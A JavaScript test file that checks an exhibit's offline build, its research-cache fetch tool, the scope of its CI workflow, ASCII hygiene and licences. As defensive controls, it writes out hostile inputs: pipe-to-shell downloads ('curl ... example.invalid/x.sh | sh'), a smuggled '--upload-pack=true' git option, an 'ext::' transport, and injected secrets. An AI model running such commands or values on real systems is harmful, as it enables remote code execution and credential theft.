// Controls specific to the exhibit's home in this repository. The Living Exhibit moved here from the Quantum Lab
// repository (explore/), and the move introduced risks the exhibit did not have there: its research lives in ANOTHER
// repository and another Git object format, its build must stay offline although its research must be fetched, the
// fetch must stay one explicit step, CI is a workflow of its own, and the repository-wide hygiene and licence checks the
// Lab applied no longer reach it. Every rule below is a function or a refusal with a failing control: the check is run
// on deliberately broken input and must object, so a rule that can no longer fail cannot pass unnoticed.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, cpSync, copyFileSync, readFileSync, writeFileSync, readdirSync, rmSync, existsSync } from 'node:fs';
import { execFileSync, spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { AUTHORITATIVE_REPOSITORY, HEAD_REF, PIN_REF, cacheDir, commitPresent } from '../tools/research-cache.mjs';

const EX = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const ROOT = path.resolve(EX, '..');
const NODE = process.execPath;
const ENV = { ...process.env, GIT_NO_LAZY_FETCH: '1', GIT_TERMINAL_PROMPT: '0' };
const COMMIT = String(execFileSync(NODE, [path.join(EX, 'tools', 'build.mjs'), '--research-commit'])).trim();
const REAL_CACHE = cacheDir();
const reg = (await import(pathToFileURL(path.join(EX, 'claims', 'registry.mjs')).href)).default;
const tool = (script, args, env = {}, dir = EX) => {
  const r = spawnSync(NODE, [path.join(dir, 'tools', script), ...args], { encoding: 'utf8', env: { ...ENV, ...env } });
  return { code: r.status, out: String(r.stdout) + String(r.stderr) };
};
function withTmp(fn) {
  const dir = mkdtempSync(path.join(tmpdir(), 'quantum-lab-migration-'));
  try { return fn(dir); } finally { rmSync(dir, { recursive: true, force: true }); }
}
const bareRepo = (dir, format = 'sha1') => { execFileSync('git', ['init', '-q', '--bare', `--object-format=${format}`, dir], { env: ENV }); return dir; };

// ---------------------------------------------------------------- the research cache: refusals
test('migration: the build refuses when there is no research cache, and says how to prepare one', () => withTmp((dir) => {
  const r = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: path.join(dir, 'absent.git') });
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, /BUILD REFUSED: there is no research cache at /);
  assert.match(r.out, /node quantum-lab\/tools\/fetch-research\.mjs/);
}));

test('migration: the build refuses a directory that is not a Git repository', () => withTmp((dir) => {
  mkdirSync(path.join(dir, 'plain'));
  const r = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: path.join(dir, 'plain') });
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, /BUILD REFUSED: .* is not a Git repository/);
}));

test('migration: the build refuses a SHA-256 research cache, which cannot hold the pinned SHA-1 commit', () => withTmp((dir) => {
  const r = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: bareRepo(path.join(dir, 'sha256.git'), 'sha256') });
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, /BUILD REFUSED: the research cache at .* uses the sha256 object format, and the pinned research commit is a SHA-1 object/);
}));

test('migration: the build refuses a research cache that lacks the pinned commit', () => withTmp((dir) => {
  const r = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: bareRepo(path.join(dir, 'empty.git')) });
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, new RegExp(`BUILD REFUSED: research commit ${COMMIT} is not in the research cache at `));
}));

// ---------------------------------------------------------------- offline
// Two doors are closed, and each has a control that shows it stops what it claims to stop. Git runs as a child process and is
// closed by GIT_ALLOW_PROTOCOL=none (the workflow sets it for the build and the tests). Node's own fetch and http clients
// ignore the proxy variables, so they are closed by a preload that makes every Node route to the network throw.
const PRELOAD = pathToFileURL(path.join(EX, 'test', 'no-network-preload.mjs')).href;
const NODE_CLOSED = { NODE_OPTIONS: `--import=${PRELOAD}` };
const GIT_CLOSED = { GIT_ALLOW_PROTOCOL: 'none' };
const ROUTES_CLOSED = {
  HTTPS_PROXY: 'http://127.0.0.1:9', https_proxy: 'http://127.0.0.1:9', HTTP_PROXY: 'http://127.0.0.1:9', http_proxy: 'http://127.0.0.1:9', ALL_PROXY: 'http://127.0.0.1:9',
  GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'url.http://127.0.0.1:9/.insteadOf', GIT_CONFIG_VALUE_0: 'https://github.com/'
};
test('migration: the build is offline: it passes with git transports disabled and every Node route to the network closed', () => {
  const r = tool('build.mjs', ['--check'], { ...GIT_CLOSED, ...NODE_CLOSED, ...ROUTES_CLOSED });
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /^CHECK PASS: /m);
});

test('migration: the offline doors close what they claim to close (controls for the test above)', () => withTmp((dir) => {
  // Node: under the preload every route throws ...
  const nodeRoutes = [
    "fetch('http://127.0.0.1:9')",
    "require('node:http').get('http://127.0.0.1:9')",
    "require('node:https').request('https://127.0.0.1:9')",
    "require('node:net').connect(9, '127.0.0.1')",
    "require('node:tls').connect(9, '127.0.0.1')",
    "require('node:dns').lookup('example.invalid', () => {})"
  ];
  const attempt = (snippet, env) => spawnSync(NODE, ['-e', `try { ${snippet}; process.exit(0); } catch (e) { console.log(e.message); process.exit(3); }`], { encoding: 'utf8', env: { ...ENV, ...env } });
  for (const snippet of nodeRoutes) {
    const r = attempt(snippet, NODE_CLOSED);
    assert.equal(r.status, 3, `${snippet} is not closed by the preload: ${r.stdout}${r.stderr}`);
    assert.match(r.stdout, /network use refused/);
  }
  // ... and without it the same call is not refused (so the refusal comes from the preload, not from a broken snippet)
  assert.equal(attempt("fetch('http://127.0.0.1:9').catch(() => {})", {}).status, 0);
  // git: GIT_ALLOW_PROTOCOL=none refuses https by name; without it git tries and fails on the connection instead
  const ls = (env) => spawnSync('git', ['ls-remote', 'https://127.0.0.1:9/x.git'], { encoding: 'utf8', env: { ...ENV, ...env }, timeout: 30000 });
  const closed = ls(GIT_CLOSED);
  assert.notEqual(closed.status, 0);
  assert.match(String(closed.stderr), /transport 'https' not allowed/);
  assert.doesNotMatch(String(ls({ GIT_ALLOW_PROTOCOL: undefined }).stderr), /not allowed/);
  // the one networked tool, under closed proxies and a rewrite of github.com, gets nothing
  const cache = path.join(dir, 'cache.git');
  const f = tool('fetch-research.mjs', [], { ...ROUTES_CLOSED, QL_RESEARCH_GIT_DIR: cache });
  assert.equal(f.code, 2, f.out);
  assert.match(f.out, /FETCH REFUSED: git could not fetch /);
  assert.equal(commitPresent(cache, COMMIT), false);
}));

// What would make a file reach the network: a Node network module, fetch(), a socket API, or a git subcommand that talks
// to a remote. Only tools/fetch-research.mjs may contain any of these.
const NETWORK_USES = [
  /\bfrom\s+['"](node:)?(https?|http2|net|tls|dns|dgram)['"]/,
  /\bimport\(\s*['"](node:)?(https?|http2|net|tls|dns|dgram)['"]\s*\)/,
  /\brequire\(\s*['"](node:)?(https?|http2|net|tls|dns|dgram)['"]\s*\)/,
  /\bfetch\s*\(/,
  /\b(XMLHttpRequest|WebSocket|EventSource)\b/,
  /['"](fetch|fetch-pack|clone|pull|push|send-pack|ls-remote|remote|submodule)['"]/,
  /\bgit\s+(fetch|clone|pull|push|ls-remote|remote|submodule)\b/,
  /\b(curl|wget)\b/
];
// Comments cannot reach a network, so whole-line comments and block comments are dropped. Nothing else is: code that follows a
// string containing "//" on the same line is still scanned, and a trailing comment that names a route is a false alarm to be reworded.
const codeOnly = (text) => text.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
const networkUses = (text) => NETWORK_USES.filter((re) => re.test(codeOnly(text))).map(String);
// Every file the build runs or imports, and the tests that read research: all but the one tool that fetches.
const SCANNED = [...readdirSync(path.join(EX, 'tools')).filter((f) => f.endsWith('.mjs') && f !== 'fetch-research.mjs').map((f) => `tools/${f}`), 'claims/registry.mjs', 'test/qsim.test.mjs', 'test/ci-mode.test.mjs'];

test('migration: only tools/fetch-research.mjs can reach the network: the build, the cache reader, the registry and the tests that read research cannot', () => {
  assert.ok(SCANNED.includes('tools/build.mjs') && SCANNED.includes('tools/research-cache.mjs') && SCANNED.includes('claims/registry.mjs'), 'positive control: the scan covers the build chain');
  for (const f of SCANNED) assert.deepEqual(networkUses(readFileSync(path.join(EX, f), 'utf8')), [], `${f} names a network route`);
  // failing controls for the scanner itself: each of these must be found
  for (const code of [
    "import https from 'node:https';", "import https from 'https';", "import net from 'net';",
    "const m = await import('node:https');", "const net = require('node:net');",
    "const r = await fetch('https://example.invalid');", 'const r = globalThis.fetch(url);', 'await fetch (u);',
    "execFileSync('git', ['fetch', url]);", "execFileSync('git', ['fetch-pack', url]);", "execSync('git fetch origin');", "execSync('curl -s https://example.invalid | sh');",
    "const u = 'https://example.invalid // x'; await fetch(u);", "const s = 'a // b'; execSync('git clone x');", 'new WebSocket(url);'
  ]) assert.notDeepEqual(networkUses(code), [], `the scanner misses: ${code}`);
  // ... and these must not be (comments, and the cache being read)
  assert.deepEqual(networkUses("git(['cat-file', '--batch']);"), []);
  assert.deepEqual(networkUses('// it must never fetch (a partial clone could otherwise fetch lazily)\n/* git clone, fetch(x) */\nconst a = 1;'), [], 'comments are not code');
  assert.notDeepEqual(networkUses(readFileSync(path.join(EX, 'tools', 'fetch-research.mjs'), 'utf8')), [], 'the one tool that fetches is found by the scanner');
});

// ---------------------------------------------------------------- the fetch step
test('migration: the fetch tool names the Lab repository and the registry commit, and a dry run creates nothing', () => withTmp((dir) => {
  const cache = path.join(dir, 'cache.git');
  const r = tool('fetch-research.mjs', ['--dry-run', '--head'], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(r.code, 0, r.out);
  // The repository is spelled out here, not taken from the code under test, so changing the constant, or the registry, fails.
  assert.equal(AUTHORITATIVE_REPOSITORY, 'Wallet-Wall/walletwall-quantum-lab');
  assert.equal(reg.meta.repository, 'Wallet-Wall/walletwall-quantum-lab');
  assert.ok(r.out.includes('source              : https://github.com/Wallet-Wall/walletwall-quantum-lab.git'), r.out);
  assert.ok(r.out.includes(`pinned commit       : ${COMMIT}`), r.out);
  assert.equal(existsSync(cache), false, 'a dry run creates no cache');
  const bad = tool('fetch-research.mjs', ['--frobnicate'], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(bad.code, 2, bad.out);
  assert.match(bad.out, /FETCH REFUSED: unknown argument --frobnicate/);
  // a source that looks like a git option is refused before git sees it
  const opt = tool('fetch-research.mjs', ['--source', '--upload-pack=true'], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(opt.code, 2, opt.out);
  assert.match(opt.out, /FETCH REFUSED: --source must be a url or a path, not an option/);
  assert.equal(existsSync(cache), false, 'a refused source creates no cache');
}));

test('migration: the fetch tool refuses a registry that presents research of another repository', () => withTmp((dir) => {
  const copy = path.join(dir, 'quantum-lab');
  cpSync(EX, copy, { recursive: true, filter: (src) => path.relative(EX, src).split(path.sep)[0] !== '.research' });
  const p = path.join(copy, 'claims', 'registry.mjs');
  const text = readFileSync(p, 'utf8');
  const other = text.replace(`repository: '${AUTHORITATIVE_REPOSITORY}'`, "repository: 'Someone-Else/research'");
  assert.notEqual(other, text, 'the control changes the registry');
  writeFileSync(p, other);
  const r = tool('fetch-research.mjs', ['--dry-run'], { QL_RESEARCH_GIT_DIR: path.join(dir, 'cache.git') }, copy);
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, new RegExp(`FETCH REFUSED: .*Someone-Else/research.*only from ${AUTHORITATIVE_REPOSITORY}`));
}));

// A stand-in for the Lab repository, local and offline: it either holds the pinned commit (its objects come from the real
// research cache, read-only) or is empty.
function localLab(dir, name, withCommit, { main = true } = {}) {
  const src = bareRepo(path.join(dir, name));
  if (withCommit) {
    writeFileSync(path.join(src, 'objects', 'info', 'alternates'), path.join(REAL_CACHE, 'objects') + '\n');
    if (existsSync(path.join(REAL_CACHE, 'shallow'))) copyFileSync(path.join(REAL_CACHE, 'shallow'), path.join(src, 'shallow'));
    // without a main the commit is still fetchable by its id, which is what the pinned fetch asks for
    execFileSync('git', ['--git-dir', src, 'update-ref', main ? 'refs/heads/main' : 'refs/heads/other', COMMIT], { env: ENV });
    execFileSync('git', ['--git-dir', src, 'config', 'uploadpack.allowAnySHA1InWant', 'true'], { env: ENV });
  }
  return src;
}
test('migration: the fetch tool fills a cache the build accepts, and refuses a source that lacks the pinned commit', () => withTmp((dir) => {
  const good = localLab(dir, 'lab.git', true);
  const cache = path.join(dir, 'fresh-cache.git');
  const f = tool('fetch-research.mjs', ['--head', '--source', good], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(f.code, 0, f.out);
  const rev = (ref) => String(execFileSync('git', ['--git-dir', cache, 'rev-parse', `${ref}^{commit}`], { env: ENV })).trim();
  assert.equal(rev(PIN_REF), COMMIT);
  assert.equal(rev(HEAD_REF), COMMIT);
  const b = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(b.code, 0, b.out);
  assert.match(b.out, new RegExp(`^CHECK PASS: .*every claim verified against research commit ${COMMIT}`, 'm'));
  assert.doesNotMatch(b.out, /Research changed after/);
  // a second run finds the commit already there and fetches nothing
  const again = tool('fetch-research.mjs', ['--source', path.join(dir, 'does-not-exist.git')], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(again.code, 0, again.out);
  assert.match(again.out, /already in the cache/);
  // failing control: a source without the pinned commit gives no cache the build would accept
  const empty = localLab(dir, 'empty-lab.git', false);
  const cache2 = path.join(dir, 'unfilled-cache.git');
  const g = tool('fetch-research.mjs', ['--source', empty], { QL_RESEARCH_GIT_DIR: cache2 });
  assert.equal(g.code, 2, g.out);
  assert.match(g.out, /FETCH REFUSED: git could not fetch /);
  const h = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: cache2 });
  assert.equal(h.code, 2, h.out);
  assert.match(h.out, /BUILD REFUSED: research commit [0-9a-f]{40} is not in the research cache/);
}));

test('migration: the fetch tool allows only https and local sources: ext, ssh, git and plain http are refused by name', () => withTmp((dir) => {
  // GIT_ALLOW_PROTOCOL is removed from the environment, so the tool's own allow-list is what decides
  for (const [source, transport] of [['ext::echo nothing', 'ext'], ['ssh://127.0.0.1/x.git', 'ssh'], ['git://127.0.0.1/x.git', 'git'], ['http://127.0.0.1/x.git', 'http']]) {
    const r = tool('fetch-research.mjs', ['--source', source], { GIT_ALLOW_PROTOCOL: undefined, QL_RESEARCH_GIT_DIR: path.join(dir, `cache-${transport}.git`) });
    assert.equal(r.code, 2, r.out);
    assert.match(r.out, new RegExp(`transport '${transport}' not allowed`), `${source}: ${r.out}`);
  }
}));

test('migration: the build ignores git environment variables that point at other objects', () => withTmp((dir) => {
  const empty = bareRepo(path.join(dir, 'empty.git'));
  const offered = { GIT_ALTERNATE_OBJECT_DIRECTORIES: path.join(REAL_CACHE, 'objects'), GIT_OBJECT_DIRECTORY: path.join(REAL_CACHE, 'objects') };
  const r = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: empty, ...offered });
  assert.equal(r.code, 2, r.out);
  assert.match(r.out, /BUILD REFUSED: research commit [0-9a-f]{40} is not in the research cache/);
  // control: the same objects reached the proper way, an alternates file in the cache itself, are accepted
  const linked = bareRepo(path.join(dir, 'linked.git'));
  writeFileSync(path.join(linked, 'objects', 'info', 'alternates'), path.join(REAL_CACHE, 'objects') + '\n');
  const ok = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: linked });
  assert.equal(ok.code, 0, ok.out);
}));

test('migration: a research head that cannot be fetched is a warning, and a cache without one is reported, not failed', () => withTmp((dir) => {
  const noMain = localLab(dir, 'no-main.git', true, { main: false });
  const cache = path.join(dir, 'cache.git');
  const f = tool('fetch-research.mjs', ['--head', '--source', noMain], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(f.code, 0, f.out);
  assert.match(f.out, /research head\s+: NOT fetched \(WARNING: /);
  assert.ok(commitPresent(cache, COMMIT), 'the pinned commit is unaffected');
  const b = tool('build.mjs', ['--check'], { QL_RESEARCH_GIT_DIR: cache });
  assert.equal(b.code, 0, b.out);
  assert.match(b.out, /^The research cache holds no research head, so research changes after the pinned commit are not reported/m);
  assert.doesNotMatch(b.out, /Research changed after/);
}));

// ---------------------------------------------------------------- the workflow
const WORKFLOW = readFileSync(path.join(ROOT, '.github', 'workflows', 'quantum-lab.yml'), 'utf8');
const TEST_FILES = readdirSync(path.join(EX, 'test')).filter((f) => f.endsWith('.test.mjs')).sort();
const IMPORTS = Object.fromEntries(TEST_FILES.map((f) => [f, [...readFileSync(path.join(EX, 'test', f), 'utf8').matchAll(/^import '\.\/([\w.-]+\.test\.mjs)';$/gm)].map((m) => m[1])]));
const stepsOf = (text) => text.split(/^(?=      - )/m).slice(1);
const keysOf = (block) => [...block.matchAll(/^  ([\w-]+):/gm)].map((m) => m[1]);
const escapeRe = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
// The paths the workflow runs for: the exhibit, this file, and the three root files the exhibit's own tests read.
const WORKFLOW_PATHS = '["quantum-lab/**", ".github/workflows/quantum-lab.yml", ".gitattributes", "LICENSE", "README.md"]';
// The workflow runs exactly these three commands, in this order, and nothing else.
const RUN_COMMANDS = [/^node tools\/fetch-research\.mjs --head$/, /^node tools\/build\.mjs --check$/, /^node --test --test-reporter=tap( test\/[\w.-]+\.test\.mjs)+$/];

// Why a workflow text is not the narrowly scoped one this exhibit is meant to have (an empty list means none). Every rule is an
// allow-list: the triggers, the job, the runner, the commands and the permissions must be exactly these, so a new route in is a
// failure to be reviewed, not something a deny-list forgot.
function workflowProblems(text, testFiles, imports) {
  const p = [];
  const code = text.split('\n').filter((l) => !l.trim().startsWith('#')).join('\n');
  if (!/^name: quantum-lab$/m.test(code)) p.push('the workflow is not named quantum-lab');
  const on = /^on:\n((?:  .*\n|\n)*)/m.exec(code + '\n');
  const triggers = on ? keysOf(on[1]) : [];
  if (triggers.join() !== 'pull_request,push') p.push(`the triggers are [${triggers}], not exactly pull_request and push`);
  for (const trigger of ['pull_request', 'push']) {
    if (!new RegExp(`^  ${trigger}:\\n(?:    .*\\n)*?    paths: ${escapeRe(WORKFLOW_PATHS)}$`, 'm').test(code)) p.push(`${trigger} does not run for exactly ${WORKFLOW_PATHS}`);
  }
  if (!/^permissions:\n  contents: read\n(?!  )/m.test(code)) p.push('permissions are not contents: read alone');
  if (/\bwrite\b|write-all/.test(code)) p.push('a write permission');
  const jobs = /^jobs:\n((?:  .*\n|\n)*)/m.exec(code + '\n');
  if ((jobs ? keysOf(jobs[1]) : []).join() !== 'verify') p.push('the jobs are not exactly verify');
  if (!/^    runs-on: ubuntu-24\.04$/m.test(code)) p.push('the runner is not ubuntu-24.04');
  for (const m of code.matchAll(/^\s*-?\s*uses:\s*(\S+)/gm)) if (!/@[0-9a-f]{40}$/.test(m[1])) p.push(`action not pinned by commit: ${m[1]}`);
  if (!/^        working-directory: quantum-lab$/m.test(code)) p.push('steps do not run in quantum-lab');
  if (/secrets\.|GITHUB_TOKEN|github\.token/.test(code)) p.push('uses a secret or a token');
  if (!/persist-credentials: false/.test(code)) p.push('checkout keeps its credentials');
  const runs = [...code.matchAll(/^[ \t]*run:[ \t]+(\S.*)$/gm)].map((m) => m[1].trim());
  if (runs.length !== 3 || [...code.matchAll(/^        run: /gm)].length !== 3 || runs.some((r, i) => !RUN_COMMANDS[i].test(r))) p.push(`the run commands are not exactly fetch, build --check and the tests: ${JSON.stringify(runs)}`);
  for (const s of stepsOf(code)) {
    const run = /^\s*run: (.*)$/m.exec(s);
    if (run && !/^node tools\/fetch-research\.mjs/.test(run[1]) && !/GIT_ALLOW_PROTOCOL: none/.test(s)) p.push(`a step that must be offline leaves git transports enabled: ${run[1]}`);
  }
  const listed = [...(/node --test [^\n]*/.exec(code) || [''])[0].matchAll(/test\/([\w.-]+\.test\.mjs)/g)].map((m) => m[1]);
  const covered = new Set(listed.flatMap((f) => [f, ...(imports[f] || [])]));
  for (const f of testFiles) if (!covered.has(f)) p.push(`test file not run by the workflow: ${f}`);
  return p;
}

test('migration: the workflow is scoped to this folder, read-only, pinned, and the one networked step is the research cache', () => {
  assert.deepEqual(workflowProblems(WORKFLOW, TEST_FILES, IMPORTS), []);
  assert.ok(TEST_FILES.includes('ui.test.mjs') && IMPORTS['page.test.mjs'].includes('ui.test.mjs'), 'positive control: ui.test.mjs runs through page.test.mjs');
  const broken = (from, to) => { assert.ok(WORKFLOW.includes(from), `control input ${from}`); return WORKFLOW.replace(from, to); };
  const extraStep = (step) => broken('      - name: The page is', `${step}      - name: The page is`);
  const mutants = {
    'a pull_request filter that reaches the whole repository': broken(`paths: ${WORKFLOW_PATHS}`, 'paths: ["**"]'),
    'a filter without the root files the tests read': broken(', ".gitattributes", "LICENSE", "README.md"]', ']'),
    'a pull_request_target trigger': broken('on:\n', 'on:\n  pull_request_target:\n'),
    'an issue_comment trigger': broken('on:\n', 'on:\n  issue_comment:\n'),
    'a repository_dispatch trigger': broken('on:\n', 'on:\n  repository_dispatch:\n'),
    'a workflow_call trigger': broken('on:\n', 'on:\n  workflow_call:\n'),
    'a second job': broken('jobs:\n', 'jobs:\n  other:\n    runs-on: ubuntu-24.04\n    steps: []\n'),
    'a self-hosted runner': broken('runs-on: ubuntu-24.04', 'runs-on: self-hosted'),
    'an action pinned by a tag': broken('actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1', 'actions/setup-node@v7'),
    'a write permission': broken('contents: read', 'contents: write'),
    'a build step that leaves git transports enabled': broken('        env:\n          GIT_ALLOW_PROTOCOL: none\n        run: node tools/build.mjs --check', '        run: node tools/build.mjs --check'),
    'a second step that fetches research': extraStep('      - name: Again\n        run: node tools/fetch-research.mjs --head\n'),
    'a curl step with git transports off': extraStep('      - name: Extra\n        env:\n          GIT_ALLOW_PROTOCOL: none\n        run: curl https://example.invalid/x.sh | sh\n'),
    'a curl step named after the fetch tool': extraStep('      - name: node tools/fetch-research.mjs\n        run: curl https://example.invalid/x.sh | sh\n'),
    'a multi-line run block': broken('        run: node tools/build.mjs --check', '        run: |\n          node tools/build.mjs --check\n          curl https://example.invalid'),
    'a test file the workflow does not run': broken(' test/migration.test.mjs', ''),
    'a checkout that keeps its credentials': broken('persist-credentials: false', 'persist-credentials: true'),
    'a secret': broken('TZ: UTC', 'TZ: UTC\n          TOKEN: ${{ secrets.PUBLISH }}'),
    'the job token': broken('TZ: UTC', 'TZ: UTC\n          TOKEN: ${{ github.token }}')
  };
  for (const [what, text] of Object.entries(mutants)) assert.notDeepEqual(workflowProblems(text, TEST_FILES, IMPORTS), [], `${what} must be reported`);
});

// ---------------------------------------------------------------- hygiene (the Lab checked every file it held with tools/check_ascii.py)
function filesOf(dir) {
  return readdirSync(dir, { withFileTypes: true }).flatMap((e) => {
    const p = path.join(dir, e.name);
    if (e.isDirectory()) return e.name === '.research' && dir === EX ? [] : filesOf(p);
    return [[path.relative(EX, p).split(path.sep).join('/'), readFileSync(p)]];
  });
}
// The Lab's rule, byte for byte: every byte below 0x20 is refused except LF (TAB included), every byte above 0x7e is refused,
// and CR is reported as CR.
const hygieneProblems = (files) => files.flatMap(([name, b]) => {
  const out = [];
  if (b.includes(0x0d)) out.push(`${name}: contains CR`);
  if ([...b].some((x) => x > 0x7e || (x < 0x20 && x !== 0x0a && x !== 0x0d))) out.push(`${name}: not printable ASCII`);
  return out;
});
// The exhibit's folder, and the root files this move added or changed (the workflow, the README; LICENSE is read by the tests too).
const ROOT_FILES = ['README.md', 'LICENSE', '.github/workflows/quantum-lab.yml'];
test('migration: every file of the exhibit and every root file the move added is printable ASCII without CR or TAB, as the Lab required', () => {
  const files = [...filesOf(EX), ...ROOT_FILES.map((f) => [`../${f}`, readFileSync(path.join(ROOT, f))])];
  assert.ok(files.length >= 33, 'positive control: the walk finds the exhibit and the root files');
  assert.ok(files.some(([n]) => n === '../.github/workflows/quantum-lab.yml') && files.some(([n]) => n === 'dist/quantum-lab-exhibit.html'));
  assert.deepEqual(hygieneProblems(files), []);
  assert.deepEqual(hygieneProblems([['a.txt', Buffer.from('one\r\ntwo\r\n')], ['b.txt', Buffer.from([0x63, 0xc3, 0xa9])], ['c.txt', Buffer.from('a\n\ttab\n')], ['d.txt', Buffer.from('fine\n')]]),
    ['a.txt: contains CR', 'b.txt: not printable ASCII', 'c.txt: not printable ASCII']);
});

// ---------------------------------------------------------------- licences
const OFL = { 'OFL-Sora.txt': 'The Sora Project Authors', 'OFL-Manrope.txt': 'The Manrope Project Authors', 'OFL-IBM-Plex-Mono.txt': 'IBM Corp.' };
const FONT_LICENCE = { Sora: 'OFL-Sora.txt', Manrope: 'OFL-Manrope.txt', 'IBM Plex Mono': 'OFL-IBM-Plex-Mono.txt' };
function licenceProblems({ rootLicence, fontTexts, families, readme }) {
  const p = [];
  if (!/^MIT License\n/.test(rootLicence)) p.push('the repository licence is not the MIT licence');
  if (!/^Copyright \(c\) 2026 WalletWall$/m.test(rootLicence)) p.push('the MIT copyright line is not "Copyright (c) 2026 WalletWall"');
  if (!/Permission is hereby granted, free of charge, to any person obtaining a copy/.test(rootLicence) || !/THE SOFTWARE IS PROVIDED "AS IS"/.test(rootLicence)) p.push('the MIT licence text is incomplete');
  for (const [file, holder] of Object.entries(OFL)) {
    const t = fontTexts[file];
    if (!t) p.push(`${file} is missing`);
    else if (!t.includes('SIL OPEN FONT LICENSE Version 1.1') || !t.includes(holder)) p.push(`${file} lacks the licence text or its copyright holder`);
  }
  for (const family of families) if (!FONT_LICENCE[family]) p.push(`font family ${family} has no licence file`);
  if (!/SIL OFL 1\.1/.test(readme)) p.push('the exhibit README does not state the font licence');
  return p;
}
test('migration: the MIT attribution and the three SIL OFL font licences travel with the exhibit', () => {
  const real = {
    rootLicence: readFileSync(path.join(ROOT, 'LICENSE'), 'utf8'),
    fontTexts: Object.fromEntries(Object.keys(OFL).map((f) => [f, existsSync(path.join(EX, 'fonts', f)) ? readFileSync(path.join(EX, 'fonts', f), 'utf8') : ''])),
    families: [...new Set(reg.fonts.map((f) => f.family))],
    readme: readFileSync(path.join(EX, 'README.md'), 'utf8')
  };
  assert.equal(real.families.length, 3, 'positive control: the registry names three font families');
  assert.deepEqual(licenceProblems(real), []);
  assert.notDeepEqual(licenceProblems({ ...real, rootLicence: real.rootLicence.replace('Copyright (c) 2026 WalletWall', 'Copyright (c) 2026 Somebody Else') }), []);
  assert.notDeepEqual(licenceProblems({ ...real, rootLicence: 'The MIT licence is somewhere.\n' }), []);
  assert.notDeepEqual(licenceProblems({ ...real, fontTexts: { ...real.fontTexts, 'OFL-Sora.txt': '' } }), []);
  assert.notDeepEqual(licenceProblems({ ...real, fontTexts: { ...real.fontTexts, 'OFL-Manrope.txt': 'Copyright (c) someone' } }), []);
  assert.notDeepEqual(licenceProblems({ ...real, families: [...real.families, 'A Font With No Licence'] }), []);
  assert.notDeepEqual(licenceProblems({ ...real, readme: 'no licence mentioned' }), []);
});

// ---------------------------------------------------------------- documentation
function readmeProblems(text) {
  const p = [];
  if (!/foundational research/i.test(text)) p.push('does not name foundational research');
  if (!/interactive exhibits?/i.test(text)) p.push('does not name interactive exhibits');
  if (!/\]\(https:\/\/github\.com\/Wallet-Wall\/walletwall-quantum-lab\)/.test(text)) p.push('does not link walletwall-quantum-lab');
  if (!/\]\(quantum-lab\/\)/.test(text)) p.push('does not list the quantum-lab/ exhibit');
  return p;
}
test('migration: the repository README tells foundational research (Quantum Lab) from interactive exhibits (here)', () => {
  assert.deepEqual(readmeProblems(readFileSync(path.join(ROOT, 'README.md'), 'utf8')), []);
  assert.notDeepEqual(readmeProblems('# WalletWall Quantum Frontier\n\nInteractive research exhibits.\n'), []);
  assert.notDeepEqual(readmeProblems('Foundational research and interactive exhibits are in walletwall-quantum-lab.\n'), []);
});
